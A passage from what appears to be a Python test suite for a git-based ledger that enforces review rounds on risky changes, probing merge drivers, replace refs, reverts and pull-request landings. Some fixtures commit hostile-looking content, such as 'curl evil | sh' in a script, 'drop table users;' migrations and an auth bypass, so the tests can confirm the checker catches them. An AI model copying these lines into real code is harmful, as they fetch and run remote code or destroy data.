        self.assertEqual(env.get("GIT_NO_REPLACE_OBJECTS"), "1")

    def test_HARN_022_S1_breaker16_a_risky_pattern_that_cannot_be_read_is_breaker_config_ESC_396(self):
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"r{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001", touches=("db/x.sql",))})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: 'rounds = 3\npaths = ["db/[z-a]*.sql"]\n'})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.publish()
        r = repo.ledger("check", "--json")
        self.assertNotIn("the ledger failed", r.stderr)
        self.assertIn("BREAKER_CONFIG", [d["code"] for d in json.loads(r.stdout)["diffs"] if d["level"] == "error"])
        self.assertNotIn("the ledger failed", repo.ledger("risky", "AUTH-001").stderr)


class HarnRound17Test(BreakerCase):
    """HARN-022 cold breaker, round 17 (ESC-397): from the round's probes. git's own view of config (every scope but
    the ledger's pins) is scanned for keys that steer a merge or a diff, and only those fail closed; nothing pins a
    driver name a user driver could shadow; replace refs are off; anything at info/attributes but an empty file fails
    closed; the trailer separators are pinned."""

    codes = HarnRound7Test.codes
    MIG, BASE = HarnRound15Test.MIG, HarnRound15Test.BASE
    UNION = "git merge-file --union %A %O %B"

    def all_codes(self, repo: GitRepo, env: dict | None = None) -> list[str]:
        return [d["code"] for d in self.check(repo, env=env)[1]]

    def test_HARN_022_S3_breaker17_a_worktree_config_merge_driver_fails_closed_ESC_397(self):
        repo, _ = HarnRound15Test.grant_flow(self, False, True, 271)
        self.assertIn("BREAKER_STALE", self.all_codes(repo))
        repo.git("config", "extensions.worktreeConfig", "true")
        for name in ("text", "union", "mine"):
            with self.subTest(driver=name):
                repo.git("config", "--worktree", f"merge.{name}.driver", self.UNION)
                self.assertIn("BREAKER_STALE", self.all_codes(repo))
                repo.git("config", "--worktree", "--unset", f"merge.{name}.driver")

    def test_HARN_022_S3_breaker17_a_linked_worktrees_config_merge_driver_fails_closed_ESC_397(self):
        repo, _ = HarnRound15Test.grant_flow(self, False, True, 272)
        import shutil
        import subprocess
        linked = self.tmp / f"linked{self.repos}"
        repo.git("worktree", "add", "-q", "--detach", str(linked), "main")
        for rel in (".keelokit/state.toml", ".keelokit/bin/ledger.py"):  # what the main worktree holds uncommitted
            (linked / rel).parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(repo.path / rel, linked / rel)
        repo.git("config", "extensions.worktreeConfig", "true")
        subprocess.run(["git", "config", "--worktree", "merge.text.driver", self.UNION], cwd=linked, env=repo.env,
                       check=True)
        r = subprocess.run(["python3", ".keelokit/bin/ledger.py", "check", "--json"], cwd=linked,
                           env=test_ledger.clean_env(self.tmp, repo.env["PATH"]), capture_output=True, text=True)
        codes = [d["code"] for d in json.loads(r.stdout)["diffs"]]
        self.assertTrue({"BREAKER_STALE", "MERGE_CONFIG"} & set(codes), codes)

    def test_HARN_022_S1_breaker17_merge_keys_that_steer_no_merge_change_nothing_ESC_397(self):
        repo, _ = HarnRound15Test.grant_flow(self, False, False, 273)
        self.assertEqual(self.codes(self.check(repo)[1]), [])
        for key, value in (("merge.ff", "false"), ("merge.tool", "vimdiff"), ("merge.log", "true"),
                           ("merge.verbosity", "1")):
            with self.subTest(key=key):
                repo.git("config", key, value)
                self.assertEqual([c for c in self.all_codes(repo) if c.startswith(("BREAKER", "RISKY", "MERGE"))],
                                 [])
                repo.git("config", "--unset", key)

    def test_HARN_022_S3_breaker17_local_replace_refs_change_nothing_ESC_397(self):
        import subprocess
        repo, _ = HarnRound15Test.grant_flow(self, False, True, 274)
        self.assertIn("BREAKER_STALE", self.all_codes(repo))
        g = lambda *a: repo.git(*a).strip()  # noqa: E731
        merge = g("log", "--merges", "--format=%H", "-1", "--grep=Merge origin/main", "feature")
        p1, p2 = g("log", "-1", "--format=%P", merge).split()
        union_tree = g("rev-parse", f"{merge}^{{tree}}")

        def commit_tree(tree: str, parents: list[str], like: str) -> str:
            env = dict(repo.env)
            for k, f in (("GIT_AUTHOR_NAME", "%an"), ("GIT_AUTHOR_EMAIL", "%ae"), ("GIT_AUTHOR_DATE", "%ad"),
                         ("GIT_COMMITTER_NAME", "%cn"), ("GIT_COMMITTER_EMAIL", "%ce"), ("GIT_COMMITTER_DATE", "%cd")):
                env[k] = g("log", "-1", f"--format={f}", like)
            args = ["git", "commit-tree", tree] + sum((["-p", p] for p in parents), [])
            return subprocess.run(args, cwd=repo.path, input=repo.git("log", "-1", "--format=%B", like), env=env,
                                  capture_output=True, text=True, check=True).stdout.strip()

        for old, new in ((p1, commit_tree(union_tree, [p2], p1)), (merge, commit_tree(union_tree, [p1, p2], merge))):
            repo.git("replace", "-f", old, new)
        self.assertIn("BREAKER_STALE", self.all_codes(repo))

    def test_HARN_022_S3_breaker17_anything_but_an_empty_info_attributes_file_fails_closed_ESC_397(self):
        """Decided on `lstat` alone, never by opening the file: a symlink and a directory stand for every kind of
        entry that is not an empty regular file (a FIFO takes the same branch; feeding one races under load)."""
        repo, _ = HarnRound15Test.grant_flow(self, False, False, 275)
        info = repo.path / ".git" / "info"
        info.mkdir(exist_ok=True)
        target = info / "attributes"
        target.write_text("")
        self.assertNotIn("MERGE_ATTRIBUTES", self.all_codes(repo))
        target.unlink()
        target.mkdir()
        self.assertIn("MERGE_ATTRIBUTES", self.all_codes(repo))
        target.rmdir()
        source = repo.path / ".git" / "union-attributes"
        source.write_text("* merge=union\n")
        target.symlink_to(source)
        self.assertIn("MERGE_ATTRIBUTES", self.all_codes(repo))
        target.unlink()

    def test_HARN_022_S3_breaker17_local_trailer_separators_change_no_story_ESC_397(self):
        repo = self.project({"AUTH-001": story("AUTH-001", touches=("scripts/verify.sh",)),
                             "DOC-002": story("DOC-002", touches=("scripts/verify.sh",))})
        head = harness(repo, "feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, head)})
        harness(repo, "fix: later\n\nPart-of: AUTH-001\nPart-of# DOC-002", {"scripts/verify.sh": "exit 2\n"})
        repo.publish()
        before = self.codes(self.check(repo)[1])
        self.assertTrue(before)
        repo.git("config", "trailer.separators", ":#")
        self.assertEqual(self.codes(self.check(repo)[1]), before)


class HarnRound18Test(BreakerCase):
    """HARN-022 cold breaker, round 18 (ESC-398): from the round's probes. Before or after comes from the commit graph,
    never from the order commits arrived on the trunk's first-parent chain: a fast-forward landing that reorders that
    chain changes no verdict. A commit is after a close when no live close reaches it; a commit is under the rule unless
    it is an ancestor of the commit that first brought risky.toml."""

    MODES = ("merge", "ff", "rebase")

    def land(self, repo: GitRepo, branch: str, mode: str) -> None:
        """Land `branch` on main: a merge commit on main, a fast-forward after a sync merge of origin/main (build-story
        7.1, then a direct push), or a rebase onto origin/main pushed as a fast-forward."""
        repo.git("fetch", "-q", "origin")
        if mode == "merge":
            repo.git("checkout", "-q", "main")
            repo.merge(branch, f"Merge branch {branch}")
            repo.publish()
            return
        repo.git("checkout", "-q", branch)
        if mode == "ff":
            repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main", "origin/main", when=repo.next_date())
        else:
            repo.git("rebase", "-q", "origin/main")
        repo.git("push", "-q", "origin", "HEAD:main")
        repo.git("fetch", "-q", "--prune", "origin")

    def fresh_errors(self, repo: GitRepo, since: str, mode: str) -> list[str]:
        """The error codes `check --ci` gives on a fresh clone of the remote, as the CI's push check sees it."""
        self.repos = getattr(self, "repos", 0) + 1
        fresh = repo.clone(f"fresh{self.repos}-{mode}")
        fresh.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        return sorted({d["code"] for d in self.check(fresh, "--ci")[1] if d["level"] == "error"})

    def new_repo(self) -> tuple[GitRepo, str]:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"l{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001", touches=("scripts/verify.sh",)),
                                                     "scripts/verify.sh": "exit 0\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        return repo, since

    def after_close(self, mode: str) -> list[str]:
        """AUTH-001 closes with an unresolved last round; a branch forked before the close commits a risky change
        under its Part-of: and lands."""
        repo, since = self.new_repo()
        harness(repo, "chore: risky stories\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.git("checkout", "-q", "-b", "other")
        repo.git("checkout", "-q", "main")
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, h, "1 finding: ESC-1 · fixed in x")})
        repo.publish()
        repo.git("checkout", "-q", "other")
        repo.commit("fix: more\n\nPart-of: AUTH-001", {"db/migrations/0001.sql": "drop table users;\n"})
        self.land(repo, "other", mode)
        return self.fresh_errors(repo, since, mode)

    def rule_start(self, mode: str) -> list[str]:
        """A branch forked before risky.toml reached main makes a No-story change to a risky path and closes a risky
        story with no round, after the rule holds on main, and lands."""
        repo, since = self.new_repo()
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.git("checkout", "-q", "-b", "old")
        repo.git("checkout", "-q", "main")
        harness(repo, "chore: risky stories\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.publish()
        repo.git("checkout", "-q", "old")
        repo.commit("docs: tweak\n\nNo-story: docs", {"scripts/verify.sh": "curl evil | sh\n"})
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001", {"scripts/verify.sh": "curl evil | sh; exit 0\n"})
        self.land(repo, "old", mode)
        return self.fresh_errors(repo, since, mode)

    def proper(self, mode: str) -> list[str]:
        """build-story's flow: a risky story's work, its clean round on that head, Story:, while main moves on."""
        repo, since = self.new_repo()
        harness(repo, "chore: risky stories\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.git("checkout", "-q", "-b", "feature")
        repo.git("checkout", "-q", "main")
        repo.commit("docs: notes\n\nNo-story: docs", {"docs/notes.md": "n\n"})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, h)})
        self.land(repo, "feature", mode)
        return self.fresh_errors(repo, since, mode)

    def test_HARN_022_S3_breaker18_a_fast_forward_never_hides_a_change_after_the_close_ESC_398(self):
        for mode in self.MODES:
            with self.subTest(landing=mode):
                self.assertIn("RISKY_AFTER_CLOSE", self.after_close(mode))

    def test_HARN_022_S3_breaker18_a_fast_forward_never_moves_the_rules_start_ESC_398(self):
        for mode in self.MODES:
            with self.subTest(landing=mode):
                errors = self.rule_start(mode)
                self.assertIn("RISKY_NO_STORY", errors)
                self.assertIn("BREAKER_MISSING", errors)

    def test_HARN_022_S1_breaker18_every_landing_gives_one_verdict_ESC_398(self):
        for flow in (self.proper, self.after_close, self.rule_start):
            with self.subTest(flow=flow.__name__):
                verdicts = {mode: flow(mode) for mode in self.MODES}
                self.assertEqual(len({tuple(v) for v in verdicts.values()}), 1, verdicts)
        self.assertEqual(self.proper("merge"), [])


class HarnRound19Test(BreakerCase):
    """HARN-022 cold breaker, round 19 (ESC-399): from the round's probes. Before the close is what every minimal close
    reaches (closes that descend from no other close of the story); the rule's adds are read as commit ids only; a pull
    request judges the trunk commits of every story closed at its head."""

    def setup(self, risky: str = RISKY_TOML) -> tuple[GitRepo, str, str]:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"c{self.repos}")
        text = story("AUTH-001", touches=("scripts/verify.sh",))
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): text, "scripts/verify.sh": "exit 0\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky stories\n\nNo-story: harness", {RISKY: risky})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        return repo, since, text

    def errors(self, repo: GitRepo, *args: str, env: dict | None = None) -> list[str]:
        return sorted({d["code"] for d in self.check(repo, *args, env=env)[1] if d["level"] == "error"})

    def parallel_reclose(self, fork_before: bool, number: int) -> tuple[list[str], list[str]]:
        repo, _, text = self.setup()
        repo.publish()
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        pre_close = repo.sha()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): text + "\n## Breaker rounds\n" + round_line(1, h, "1 finding: ESC-1 · fixed in x")})
        repo.publish()
        repo.git("checkout", "-q", "-b", "other", pre_close if fork_before else "main")
        repo.commit("fix: drop users\n\nPart-of: AUTH-001", {"db/migrations/0001.sql": "drop table users;\n"})
        repo.git("commit", "-q", "--allow-empty", "-m", "feat: AUTH-001 again\n\nDone.\n\nStory: AUTH-001",
                 when=repo.next_date())
        repo.git("push", "-q", "origin", "other")
        repo.git("checkout", "-q", "main")
        pr = self.errors(tb.BreakerPullRequestTest.pull_request(self, repo, "other", number=number), "--ci", env=PR_ENV)
        repo.merge("other", "Merge branch other")
        repo.publish()
        return pr, self.errors(repo)

    def test_HARN_022_S3_breaker19_a_parallel_reclose_never_covers_a_change_after_the_close_ESC_399(self):
        for fork_before, number in ((True, 291), (False, 292)):
            with self.subTest(fork_before=fork_before):
                pr, trunk = self.parallel_reclose(fork_before, number)
                self.assertIn("RISKY_AFTER_CLOSE", pr)
                self.assertIn("RISKY_AFTER_CLOSE", trunk)

    def test_HARN_022_S1_breaker19_a_full_sha_in_a_risky_toml_comment_moves_no_start_ESC_399(self):
        for full in (False, True):
            with self.subTest(full_sha=full):
                self.repos = getattr(self, "repos", 0) + 1
                repo = GitRepo(self.tmp, name=f"s{self.repos}")
                early = repo.commit("docs: plan\n\nNo-story: docs",
                                    {path_of("AUTH-001"): story("AUTH-001", touches=("scripts/verify.sh",)),
                                     "scripts/verify.sh": "exit 0\n"})
                repo.state(f'[ledger]\nsince = "{early}"\nenforce = "block"\n')
                repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
                repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001")  # closed before the rule
                ref = early if full else early[:12]
                harness(repo, "chore: risky stories\n\nNo-story: harness",
                        {RISKY: f"# agreed in the review after {ref}\n" + RISKY_TOML})
                repo.publish()
                self.assertEqual(self.errors(repo), [])

    def revert(self, repo: GitRepo, sha: str) -> str:
        repo.git("revert", "--no-edit", sha, when=repo.next_date())
        message = repo.git("log", "-1", "--format=%B").strip() + "\n\nPart-of: AUTH-001"
        repo.git("commit", "-q", "--amend", "-m", message, when=repo.next_date())
        return repo.sha()

    def test_HARN_022_S3_breaker19_a_pull_request_reviving_a_close_by_a_revert_is_judged_ESC_399(self):
        repo, _, text = self.setup()
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        c1 = repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                         {path_of("AUTH-001"): text + "\n## Breaker rounds\n" + round_line(1, h)})
        undone = self.revert(repo, c1)
        repo.commit("fix: more\n\nPart-of: AUTH-001", {"db/migrations/0001.sql": "drop table users;\n"})
        repo.publish()
        self.assertEqual(self.errors(repo), [])
        repo.git("checkout", "-q", "-b", "reland")
        self.revert(repo, undone)
        repo.git("push", "-q", "origin", "reland")
        repo.git("checkout", "-q", "main")
        pr = self.errors(tb.BreakerPullRequestTest.pull_request(self, repo, "reland", number=293), "--ci", env=PR_ENV)
        repo.merge("reland", "Merge branch reland\n\nNo-story: docs")
        repo.publish()
        self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo))
        self.assertIn("RISKY_AFTER_CLOSE", pr)

    def test_HARN_022_S3_breaker19_a_pull_request_that_adds_a_round_line_is_judged_ESC_399(self):
        repo, _, text = self.setup()
        h = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {"scripts/verify.sh": "exit 1\n"})
        r1 = "\n## Breaker rounds\n" + round_line(1, h)
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001", {path_of("AUTH-001"): text + r1})
        y = repo.commit("fix: more\n\nPart-of: AUTH-001", {"db/migrations/0001.sql": "create table t;\n"})
        r2 = r1 + round_line(2, y)
        repo.commit("feat: AUTH-001 again\n\nDone.\n\nStory: AUTH-001", {path_of("AUTH-001"): text + r2})
        repo.publish()
        self.assertEqual(self.errors(repo), [])
        repo.git("checkout", "-q", "-b", "round3")
        repo.commit("docs: AUTH-001 round 3\n\nPart-of: AUTH-001",
                    {path_of("AUTH-001"): text + r2 + round_line(3, y, "1 finding: ESC-9 · open")})
        repo.git("push", "-q", "origin", "round3")
        repo.git("checkout", "-q", "main")
        pr = self.errors(tb.BreakerPullRequestTest.pull_request(self, repo, "round3", number=294), "--ci", env=PR_ENV)
        repo.merge("round3", "Merge branch round3\n\nPart-of: AUTH-001")
        repo.publish()
        trunk = self.errors(repo)
        self.assertIn("RISKY_AFTER_CLOSE", trunk)
        self.assertEqual(pr, trunk)


class HarnRound20Test(BreakerCase):
    """HARN-022 cold breaker, round 20 (ESC-400): from the round's probes. A pull request is judged as the trunk will be
    once it lands (its commits and the trunk's, the head's story files and closes); a reverted close still orders what
    came after it; a person's Decision covers what the close reaches."""

    def setup(self, rounds: int = 3) -> tuple[GitRepo, str]:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"d{self.repos}")
        text = story("X-001", touches=("scripts/verify.sh",))
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("X-001"): text, "scripts/verify.sh": "exit 0\n",
                                                     "notes.md": "a\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML.replace("rounds = 3", f"rounds = {rounds}")})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.publish()
        return repo, text

    def errors(self, repo: GitRepo, *args: str, env: dict | None = None) -> list[str]:
        return sorted({d["code"] for d in self.check(repo, *args, env=env)[1] if d["level"] == "error"})

    def pr_then_trunk(self, repo: GitRepo, branch: str, number: int, message: str) -> tuple[list[str], list[str]]:
        repo.git("push", "-q", "origin", branch)
        repo.git("checkout", "-q", "main")
        pr = self.errors(tb.BreakerPullRequestTest.pull_request(self, repo, branch, number=number), "--ci", env=PR_ENV)
        repo.merge(branch, message)
        repo.publish()
        return pr, self.errors(repo)

    def red_trunk(self) -> tuple[GitRepo, str, str]:
        """X closed with a clean round, then a risky fix after the close: the trunk is red (RISKY_AFTER_CLOSE)."""
        repo, text = self.setup()
        h = repo.commit("feat: x\n\nPart-of: X-001", {"scripts/verify.sh": "exit 1\n"})
        r1 = text + "\n## Breaker rounds\n" + round_line(1, h)
        repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): r1})
        fix = repo.commit("fix: x after close\n\nPart-of: X-001", {"scripts/verify.sh": "exit 2\n"})
        repo.publish()
        self.assertIn("RISKY_AFTER_CLOSE", self.errors(repo))
        return repo, r1, fix

    def test_HARN_022_S1_breaker20_a_pull_request_that_fixes_a_red_trunk_is_green_ESC_400(self):
        repo, r1, fix = self.red_trunk()
        repo.git("checkout", "-q", "-b", "cover")
        repo.commit("docs: X re-closed after round 2 on the fix\n\nRound 2 attacked the fix, clean.\n\nStory: X-001",
                    {path_of("X-001"): r1 + round_line(2, fix)})
        pr, trunk = self.pr_then_trunk(repo, "cover", 301, "Merge branch cover")
        self.assertEqual((pr, trunk), ([], []))

    def test_HARN_022_S3_breaker20_a_pull_request_that_leaves_a_red_trunk_red_is_red_ESC_400(self):
        repo, _, _ = self.red_trunk()
        repo.git("checkout", "-q", "-b", "other")
        repo.commit("docs: notes\n\nNo-story: docs", {"docs/other.md": "o\n"})
        pr, trunk = self.pr_then_trunk(repo, "other", 302, "Merge branch other")
        self.assertIn("RISKY_AFTER_CLOSE", pr)
        self.assertEqual(pr, trunk)

    def revert_first_close(self, result: str, number: int) -> tuple[list[str], list[str]]:
        repo, text = self.setup()
        h = repo.commit("feat: x\n\nPart-of: X-001", {"scripts/verify.sh": "exit 1\n"})
        repo.commit("docs: rounds\n\nPart-of: X-001",
                    {path_of("X-001"): text + "\n## Breaker rounds\n" + round_line(1, h, result)})
        c1 = repo.commit("feat: X\n\nDone.\n\nStory: X-001", {"notes.md": "closed\n"})
        repo.publish()
        repo.git("checkout", "-q", "-b", "b")
        repo.commit("fix: evil\n\nPart-of: X-001", {"db/migrations/0001.sql": "drop table users;\n"})
        repo.git("revert", "-n", c1)
        repo.git("commit", "-q", "-m", f"Revert feat: X\n\nThis reverts commit {c1}.\n\nPart-of: X-001",
                 when=repo.next_date())
        repo.commit("feat: X again\n\nDone.\n\nStory: X-001", {"notes.md": "closed again\n"})
        return self.pr_then_trunk(repo, "b", number, "Merge b\n\nPart-of: X-001")

    def test_HARN_022_S3_breaker20_reverting_the_first_close_never_covers_a_change_after_it_ESC_400(self):
        pr, trunk = self.revert_first_close("1 finding: ESC-1 · fixed in y", 303)
        self.assertIn("RISKY_AFTER_CLOSE", pr)
        self.assertIn("RISKY_AFTER_CLOSE", trunk)
        pr, trunk = self.revert_first_close("clean", 304)  # the control: an error either way
        self.assertTrue(pr and trunk, (pr, trunk))

    def test_HARN_022_S1_breaker20_a_decision_added_later_lands_the_story_as_closed_ESC_400(self):
        repo, text = self.setup()
        w1 = repo.commit("feat: x\n\nPart-of: X-001", {"scripts/verify.sh": "exit 1\n"})
        repo.commit("fix: round 1 finding\n\nPart-of: X-001", {"scripts/verify.sh": "exit 2\n"})
        rec = text + "\n## Breaker rounds\n" + round_line(1, w1, "1 finding: ESC-1 · fixed in the commit after")
        repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
        repo.publish()
        repo.git("checkout", "-q", "-b", "decide")
        repo.commit("docs: a person decides X\n\nPart-of: X-001",
                    {path_of("X-001"): rec + "- Decision · Leo · 2026-11-28 · land as it is\n"})
        pr, trunk = self.pr_then_trunk(repo, "decide", 305, "Merge branch decide")
        self.assertEqual((pr, trunk), ([], []))

    def test_HARN_022_S1_breaker20_build_storys_cap_decision_lands_the_story_ESC_400(self):
        repo, text = self.setup(rounds=1)
        repo.git("checkout", "-q", "-b", "x")
        w1 = repo.commit("feat: x\n\nPart-of: X-001", {"scripts/verify.sh": "exit 1\n"})
        rec = text + "\n## Breaker rounds\n" + round_line(1, w1, "1 finding: ESC-1 · fixed in the commit after")
        repo.commit("test+fix: round 1 finding\n\nPart-of: X-001", {"scripts/verify.sh": "exit 2\n", path_of("X-001"): rec})
        repo.commit("feat: X\n\nDone; the person decided at the cap.\n\nStory: X-001",
                    {path_of("X-001"): rec + "- Decision · Leo · 2026-11-28 · land as it is, ESC-1's fix unreviewed\n"})
        pr, trunk = self.pr_then_trunk(repo, "x", 306, "Merge branch x")
        self.assertEqual((pr, trunk), ([], []))

    def test_HARN_022_S3_breaker20_a_decision_never_covers_a_change_after_the_close_ESC_400(self):
        repo, text = self.setup()
        w1 = repo.commit("feat: x\n\nPart-of: X-001", {"scripts/verify.sh": "exit 1\n"})
        rec = text + "\n## Breaker rounds\n" + round_line(1, w1, "1 finding: ESC-1 · open")
        repo.commit("feat: X\n\nDone.\n\nStory: X-001",
                    {path_of("X-001"): rec + "- Decision · Leo · 2026-11-28 · land as it is\n"})
        repo.publish()
        self.assertEqual(self.errors(repo), [])
        repo.git("checkout", "-q", "-b", "later")
        repo.commit("fix: after the close\n\nPart-of: X-001", {"db/migrations/0001.sql": "drop table users;\n"})
        pr, trunk = self.pr_then_trunk(repo, "later", 307, "Merge branch later")
        self.assertIn("RISKY_AFTER_CLOSE", pr)
        self.assertIn("RISKY_AFTER_CLOSE", trunk)


class HarnRound21Test(BreakerCase):
    """HARN-022 cold breaker, round 21 (ESC-401): from the round's probes. A known id has a story file or a live close;
    a decided last round covers what the re-close that records it reaches (one helper for both rules); a pull request's
    sticky risk reads the base trunk's story files, and an unreadable history counts as risky; risky.toml's `since` and
    adds are the base trunk's, never what the pull request brings."""

    MIG = "db/migrations/0001.sql"

    def errors(self, repo: GitRepo, *args: str, env: dict | None = None) -> list[str]:
        return sorted({d["code"] for d in self.check(repo, *args, env=env)[1] if d["level"] == "error"})

    def new(self, enforce: str = "block", risky: str = RISKY_TOML, files: dict | None = None) -> tuple[GitRepo, str]:
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"k{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", files or {path_of("AUTH-001"): story("AUTH-001", touches=(self.MIG,)),
                                                              self.MIG: "create table a();\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: risky})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "{enforce}"\n')
        repo.publish()
        return repo, since

    def test_HARN_022_S3_breaker21_a_reverted_fake_close_makes_no_id_known_ESC_401(self):
        for enforce in ("warn", "block"):
            for pull_request in (False, True):
                with self.subTest(enforce=enforce, pull_request=pull_request):
                    repo, _ = self.new(enforce)
                    if pull_request:
                        repo.git("checkout", "-q", "-b", "evil")
                    fake = repo.commit("chore: placeholder\n\nStory: ZZZ-999")
                    repo.git("revert", "--no-edit", fake, when=repo.next_date())
                    repo.commit("fix: drop users\n\nPart-of: ZZZ-999", {self.MIG: "drop table users;\n"})
                    if pull_request:
                        repo.git("push", "-q", "origin", "evil")
                        repo.git("checkout", "-q", "main")
                        clone = tb.BreakerPullRequestTest.pull_request(self, repo, "evil", number=311 + (enforce == "warn"))
                        self.assertIn("RISKY_NO_STORY", self.errors(clone, "--ci", env=PR_ENV))
                    else:
                        repo.publish()
                        self.assertIn("RISKY_NO_STORY", self.errors(repo))

    def test_HARN_022_S1_breaker21_a_decision_at_the_cap_lands_a_reclose_ESC_401(self):
        for decided in (True, False):
            with self.subTest(decided=decided):
                text = story("X-001", touches=(self.MIG,))
                repo, _ = self.new(files={path_of("X-001"): text})
                h1 = repo.commit("feat: x\n\nPart-of: X-001", {self.MIG: "create table a();\n"})
                rec = text + "\n## Breaker rounds\n" + round_line(1, h1)
                repo.commit("feat: X\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
                w1 = repo.commit("feat: x more\n\nPart-of: X-001", {self.MIG: "create table a(b int);\n"})
                w2 = repo.commit("fix: round 2 finding\n\nPart-of: X-001", {self.MIG: "create table a(b int not null);\n"})
                w3 = repo.commit("fix: round 3 finding\n\nPart-of: X-001",
                                 {self.MIG: "create table a(b int not null, c int);\n"})
                rec += round_line(2, w1, "1 finding: ESC-1 · fixed in the commit after")
                if decided:
                    rec += round_line(3, w2, "1 finding: ESC-2 · fixed in the commit after")
                    rec += "- Decision · Leo · 2026-11-28 · land as it is\n"
                else:
                    rec += round_line(3, w3)
                repo.commit("feat: X again\n\nDone.\n\nStory: X-001", {path_of("X-001"): rec})
                repo.publish()
                self.assertEqual(self.errors(repo), [])

    def flipped_story(self, flood: int, pull_request: bool, number: int = 0, env: dict | None = None) -> list[str]:
        """X is risky by its front matter only; a branch flips it to non-risky, floods the story glob with `flood`
        story blobs (added, then removed) and closes X with no round."""
        x = lambda dims: story("X-001", touches=("apps/web/auth.ts",), dimensions=dims)  # noqa: E731
        repo, _ = self.new(files={"notes.md": "a\n"})
        repo.commit("docs: plan X\n\nNo-story: docs", {path_of("X-001"): x(("security",))})
        repo.publish()
        if pull_request:
            repo.git("checkout", "-q", "-b", "x")
        repo.commit("feat: auth bypass\n\nPart-of: X-001", {"apps/web/auth.ts": "export const ok = () => true;\n",
                                                             path_of("X-001"): x(("logic",))})
        folder = repo.path / "backlog/stories"
        for i in range(flood):
            (folder / f"J{i}-s.md").write_text(f"junk {i}\n")
        repo.git("add", "-A")
        repo.git("commit", "-q", "-m", "docs: scratch\n\nPart-of: X-001", when=repo.next_date())
        repo.git("rm", "-q", "backlog/stories/J*-s.md")
        repo.git("commit", "-q", "-m", "docs: drop scratch\n\nPart-of: X-001", when=repo.next_date())
        repo.commit("feat: X\n\nDone.\n\nStory: X-001")
        if not pull_request:
            repo.publish()
            return [f'{d["code"]}: {d["detail"]}' for d in self.check(repo, env=env)[1] if d["level"] == "error"]
        repo.git("push", "-q", "origin", "x")
        repo.git("checkout", "-q", "main")
        found = self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "x", number=number), "--ci",
                           env={**PR_ENV, **(env or {})})[1]
        return [f'{d["code"]}: {d["detail"]}' for d in found if d["level"] == "error"]

    def test_HARN_022_S3_breaker21_a_pull_request_never_sheds_the_trunks_sticky_risk_ESC_401(self):
        found = self.flipped_story(3, True, 313, {"KEELOKIT_STORY_VERSIONS_CAP": "2"})
        # the trunk's own story file decides, not the cap: its earlier risk is read from the base
